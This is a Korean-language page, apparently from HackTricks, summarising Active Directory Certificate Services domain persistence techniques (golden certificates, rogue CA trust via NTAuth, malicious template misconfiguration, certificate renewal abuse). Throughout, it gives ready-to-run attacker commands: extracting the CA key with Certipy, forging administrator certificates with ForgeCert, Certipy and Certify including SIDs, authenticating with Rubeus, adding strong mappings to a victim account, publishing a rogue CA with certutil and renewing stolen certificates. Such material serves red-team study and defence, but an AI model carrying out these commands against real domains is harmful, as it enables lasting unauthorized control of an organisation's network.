# <span class="translation-source-anchor" id="ad-cs-domain-persistence"></span>AD CS 도메인 지속성

{{#include ../../../banners/hacktricks-training.md}}

**[https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)에서 공유된 도메인 지속성 기법을 요약한 내용입니다.** 자세한 내용은 해당 문서를 확인하세요.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="forging-certificates-with-stolen-ca-certificates-golden-certificate---dpersist1"></span>도난한 CA 인증서로 인증서 위조(골든 인증서) - DPERSIST1

인증서가 CA 인증서인지 어떻게 알 수 있나요?

다음 조건을 여러 개 충족하면 인증서가 CA 인증서라고 판단할 수 있습니다.<sup>[[5]](#references)</sup>

- 인증서는 CA 서버에 저장되며, 개인 키는 컴퓨터의 DPAPI로 보호됩니다. 운영 체제가 지원하는 경우 TPM/HSM 같은 하드웨어로 보호할 수도 있습니다.
- 인증서의 발급자(Issuer) 필드와 주체(Subject) 필드가 모두 CA의 고유 이름과 일치합니다.
- "CA 버전" 확장은 CA 인증서에만 포함됩니다.
- 인증서에 EKU(확장 키 사용) 필드가 없습니다.

이 인증서의 개인 키를 추출하는 데 지원되는 방법은 CA 서버의 `certsrv.msc` 도구에서 기본 제공 GUI를 사용하는 것입니다. 그러나 이 인증서는 시스템에 저장된 다른 인증서와 다르지 않으므로, [THEFT2 기법](certificate-theft.md#user-certificate-theft-via-dpapi-theft2)과 같은 방법으로 추출할 수 있습니다.

Certipy를 사용해 다음 명령으로 인증서와 개인 키를 가져올 수도 있습니다.<sup>[[2]](#references)</sup>

```bash
certipy ca 'corp.local/administrator@ca.corp.local' -hashes :123123.. -backup
```

CA 인증서와 개인 키를 `.pfx` 형식으로 획득한 후에는 [ForgeCert](https://github.com/GhostPack/ForgeCert)와 같은 도구를 사용해 유효한 인증서를 생성할 수 있습니다:

```bash
# Generating a new certificate with ForgeCert
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword Password123! --Subject "CN=User" --SubjectAltName localadmin@theshire.local --NewCertPath localadmin.pfx --NewCertPassword Password123!

# Generating a new certificate with certipy
certipy forge -ca-pfx CORP-DC-CA.pfx -upn administrator@corp.local -subject 'CN=Administrator,CN=Users,DC=CORP,DC=LOCAL'

# Authenticating using the new certificate with Rubeus
Rubeus.exe asktgt /user:localdomain /certificate:C:\ForgeCert\localadmin.pfx /password:Password123!

# Authenticating using the new certificate with certipy
certipy auth -pfx administrator_forged.pfx -dc-ip 172.16.126.128
```

> [!WARNING]
> 인증서 위조가 성공하려면 대상 사용자가 활성 상태이고 Active Directory에서 인증할 수 있어야 합니다. krbtgt와 같은 특수 계정의 인증서를 위조하는 것은 효과가 없습니다.

위조된 인증서는 지정된 만료일까지 **유효**하며, **루트 CA 인증서가 유효한 동안**에도 유효합니다(보통 5년에서 **10년 이상**). 또한 **컴퓨터**에도 유효하므로, **S4U2Self**와 결합하면 공격자는 CA 인증서가 유효한 동안 **모든 도메인 컴퓨터에서 지속성을 유지할 수 있습니다** .\
또한 이 방법으로 **생성된 인증서**는 CA가 이를 알지 못하므로 **폐기할 수 없습니다** .

### <span class="translation-source-anchor" id="operating-under-strong-certificate-mapping-enforcement-2025"></span>강력한 인증서 매핑 적용(2025년 이후) 환경에서 작동하기

2025년 2월 11일부터(KB5014754 배포 이후) 도메인 컨트롤러는 인증서 매핑에 기본적으로 **전체 적용**을 사용합니다. 즉, 위조된 인증서는 다음 중 하나를 충족해야 합니다:

- 대상 계정에 대한 강력한 바인딩(예: SID 보안 확장)을 포함하거나,
- 대상 개체의 `altSecurityIdentities` 특성에 설정된 명시적 강력 매핑과 짝을 이루어야 합니다.<sup>[[1]](#references)</sup>

지속성을 위한 신뢰할 수 있는 방법은 도난한 엔터프라이즈 CA에 연결되는 위조 인증서를 발급한 다음, 피해자 주체에 명시적 강력 매핑을 추가하는 것입니다:

```powershell
# Example: map a forged cert to a target account using Issuer+Serial (strong mapping)
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'           # reverse DN format expected by AD
$SerialR = '1200000000AC11000000002B'                  # serial in reversed byte order
$Map     = "X509:<I>$Issuer<SR>$SerialR"             # strong mapping format
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

참고
- SID 보안 확장을 포함하는 위조 인증서를 만들 수 있다면, 전체 적용 상태에서도 암시적으로 매핑됩니다. 그렇지 않으면 명시적 강력 매핑을 사용하는 것이 좋습니다. 명시적 매핑에 대한 자세한 내용은 [계정 지속성](account-persistence.md)을 참조하세요.
- 인증서 폐기는 여기서 방어자에게 도움이 되지 않습니다. 위조된 인증서는 CA 데이터베이스에 없으므로 폐기할 수 없습니다.

#### <span class="translation-source-anchor" id="full-enforcement-compatible-forging-sid-aware"></span>Full Enforcement 호환 위조(SID 인식)

업데이트된 도구를 사용하면 SID를 직접 포함할 수 있으므로, DC가 취약한 매핑을 거부하더라도 골든 인증서를 계속 사용할 수 있습니다.<sup>[[3]](#references)</sup>

```bash
# Certify 2.0 integrates ForgeCert and can embed SID
Certify.exe forge --ca-pfx CORP-DC-CA.pfx --ca-pass Password123! \
  --upn administrator@corp.local --sid S-1-5-21-1111111111-2222222222-3333333333-500 \
  --outfile administrator_sid.pfx

# Certipy also supports SID in forged certs
certipy forge -ca-pfx CORP-DC-CA.pfx -upn administrator@corp.local \
  -sid S-1-5-21-1111111111-2222222222-3333333333-500 -out administrator_sid.pfx
```

SID를 포함하면 모니터링 대상일 수 있는 `altSecurityIdentities`를 건드리지 않고도 강력한 매핑 검사를 통과할 수 있습니다.

## <span class="translation-source-anchor" id="trusting-rogue-ca-certificates---dpersist2"></span>불량 CA 인증서 신뢰 - DPERSIST2

`NTAuthCertificates` 개체는 Active Directory(AD)에서 사용하는 `cacertificate` 특성에 하나 이상의 **CA 인증서**를 포함하도록 정의되어 있습니다. **도메인 컨트롤러**의 검증 과정에서는 `NTAuthCertificates` 개체에서 인증을 수행하는 **인증서**의 발급자 필드에 **지정된 CA**와 일치하는 항목을 확인합니다. 일치하는 항목이 있으면 인증이 진행됩니다.<sup>[[5]](#references)</sup>

공격자는 이 AD 개체를 제어할 수 있는 경우 자체 서명된 CA 인증서를 `NTAuthCertificates` 개체에 추가할 수 있습니다. 일반적으로 **포리스트 루트 도메인**의 **엔터프라이즈 관리자** 그룹 구성원과 **도메인 관리자** 또는 **관리자**에게만 이 개체를 수정할 권한이 부여됩니다. `certutil.exe`를 사용하고 `certutil.exe -dspublish -f C:\Temp\CERT.crt NTAuthCA` 명령을 실행하여 `NTAuthCertificates` 개체를 편집하거나, [**PKI 상태 도구**](https://docs.microsoft.com/en-us/troubleshoot/windows-server/windows-security/import-third-party-ca-to-enterprise-ntauth-store#method-1---import-a-certificate-by-using-the-pki-health-tool)를 사용할 수도 있습니다.

이 기법에 유용한 추가 명령:

```bash
# Add/remove and inspect the Enterprise NTAuth store
certutil -enterprise -f -AddStore NTAuth C:\Temp\CERT.crt
certutil -enterprise -viewstore NTAuth
certutil -enterprise -delstore NTAuth <Thumbprint>

# (Optional) publish into AD CA containers to improve chain building across the forest
certutil -dspublish -f C:\Temp\CERT.crt RootCA          # CN=Certification Authorities
certutil -dspublish -f C:\Temp\CERT.crt CA               # CN=AIA
```

이 기능은 앞서 설명한 ForgeCert를 사용해 인증서를 동적으로 생성하는 방법과 함께 사용할 때 특히 유용합니다.

> 2025년 이후의 매핑 고려 사항: 불량 CA를 NTAuth에 추가하면 발급 CA에 대한 신뢰만 설정됩니다. DC가 **완전 적용** 모드일 때 로그온에 리프 인증서를 사용하려면, 리프 인증서에 SID 보안 확장이 포함되어 있거나 대상 개체에 강력한 명시적 매핑이 있어야 합니다(예: `altSecurityIdentities`의 발급자+일련 번호). {{#ref}}account-persistence.md{{#endref}}를 참조하세요.

## <span class="translation-source-anchor" id="malicious-misconfiguration---dpersist3"></span>악의적인 잘못된 구성 - DPERSIST3

AD CS 구성 요소의 **보안 설명자 수정**을 통한 **지속성** 확보 기회는 다양합니다. "[도메인 권한 상승](domain-escalation.md)" 섹션에 설명된 수정 사항은 권한을 높인 공격자가 악의적으로 적용할 수 있습니다. 여기에는 다음과 같은 민감한 구성 요소에 "제어 권한"(예: WriteOwner/WriteDACL 등)을 추가하는 작업이 포함됩니다.<sup>[[5]](#references)</sup>

- **CA 서버의 AD 컴퓨터** 개체
- **CA 서버의 RPC/DCOM 서버**
- **`CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`** 에 있는 모든 **하위 AD 개체 또는 컨테이너** (예: 인증서 템플릿 컨테이너, 인증 기관 컨테이너, NTAuthCertificates 개체 등)
- 조직에서 **CA 또는 템플릿 제어 권한을 명시적으로 위임한 AD 그룹** . 기본 제공되는 Cert Publishers 그룹은 AD의 사용자 개체에 인증서를 게시할 권한이 있지만, 그룹에 속해 있다는 사실만으로 CA 또는 템플릿 제어 권한이나 등록 권한이 부여되지는 않습니다. 관련 CA 및 템플릿 권한을 각각 확인하세요. [Microsoft의 Cert Publishers 설명](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-identifiers) 및 [인증서 템플릿 권한](https://learn.microsoft.com/en-us/intune/configmgr/protect/plan-design/planning-for-certificate-template-permissions)을 참조하세요.

악의적인 설정의 예로, 도메인에서 **상승된 권한**을 가진 공격자가 기본 **`User`** 인증서 템플릿에 **`WriteOwner`** 권한을 추가하고, 해당 권한의 주체를 자신으로 지정하는 경우를 들 수 있습니다. 이를 악용하려면 공격자는 먼저 **`User`** 템플릿의 소유권을 자신에게 이전합니다. 그런 다음 템플릿에서 **`mspki-certificate-name-flag`** 를 **1**로 설정해 **`ENROLLEE_SUPPLIES_SUBJECT`** 를 활성화하면, 사용자가 요청에 주체 대체 이름을 지정할 수 있습니다. 이후 공격자는 **템플릿**을 사용해 **인증서를 등록**하고 대체 이름으로 **도메인 관리자** 이름을 지정한 다음, 획득한 인증서를 DA로 인증하는 데 사용할 수 있습니다.

공격자가 장기적인 도메인 지속성을 위해 설정할 수 있는 실용적인 항목(자세한 내용과 탐지 방법은 {{#ref}}domain-escalation.md{{#endref}} 참조):

- 요청자가 요청에서 SAN을 지정하도록 허용하는 CA 정책 플래그(예: `EDITF_ATTRIBUTESUBJECTALTNAME2` 활성화). 이를 통해 ESC1과 유사한 공격 경로를 계속 악용할 수 있습니다.
- 인증에 사용할 수 있는 인증서 발급을 허용하는 템플릿 DACL 또는 설정(예: Client Authentication EKU 추가, `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` 활성화).
- 방어자가 정리를 시도할 경우 악성 발급자를 지속해서 다시 추가할 수 있도록 `NTAuthCertificates` 개체 또는 CA 컨테이너를 제어합니다.

> [!TIP]
> KB5014754 이후 보안이 강화된 환경에서는 이러한 잘못된 설정과 명시적인 강력 매핑(`altSecurityIdentities`)을 함께 사용하면 DC에서 강력 매핑을 적용하더라도 발급되거나 위조된 인증서를 계속 사용할 수 있습니다.

### <span class="translation-source-anchor" id="certificate-renewal-abuse-esc14-for-persistence"></span>지속성을 위한 인증서 갱신 악용(ESC14)

인증에 사용할 수 있는 인증서(또는 Enrollment Agent 인증서)를 탈취하면, 발급 템플릿이 계속 게시되어 있고 CA가 발급자 체인을 계속 신뢰하는 한 **무기한 갱신**할 수 있습니다. 갱신하면 원래의 ID 연결 정보는 유지하면서 유효 기간이 연장되므로, 템플릿을 수정하거나 CA를 다시 게시하지 않는 한 접근 권한을 제거하기 어렵습니다.<sup>[[4]](#references)</sup>

```bash
# Renew a stolen user cert to extend validity
certipy req -ca CORP-DC-CA -template User -pfx stolen_user.pfx -renew -out user_renewed_2026.pfx

# Renew an on-behalf-of cert issued via an Enrollment Agent
certipy req -ca CORP-DC-CA -on-behalf-of 'CORP/victim' -pfx agent.pfx -renew -out victim_renewed.pfx
```

도메인 컨트롤러가 **전체 적용** 모드라면 `-sid <victim SID>`를 추가하거나 SID 보안 확장이 계속 포함된 템플릿을 사용하여, `altSecurityIdentities`를 변경하지 않고도 갱신된 최종 인증서가 계속 강력하게 매핑되도록 하세요. CA 관리자 권한이 있는 공격자는 인증서를 발급하기 전에 `policy\RenewalValidityPeriodUnits`도 조정해 갱신된 인증서의 유효 기간을 늘릴 수 있습니다.<sup>[[2]](#references)[[4]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft KB5014754 – Windows 도메인 컨트롤러의 인증서 기반 인증 변경 사항(적용 일정 및 강력 매핑)](https://support.microsoft.com/en-au/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [Certipy – 명령어 참조 및 forge/auth 사용법](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [3] [SpecterOps – Certify 2.0(SID 지원이 통합된 forge)](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [ESC14 인증서 갱신 악용 개요](https://www.adcs-security.com/attacks/esc14)
- [5] [SpecterOps – Certified Pre-Owned: Active Directory 인증서 서비스 악용](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
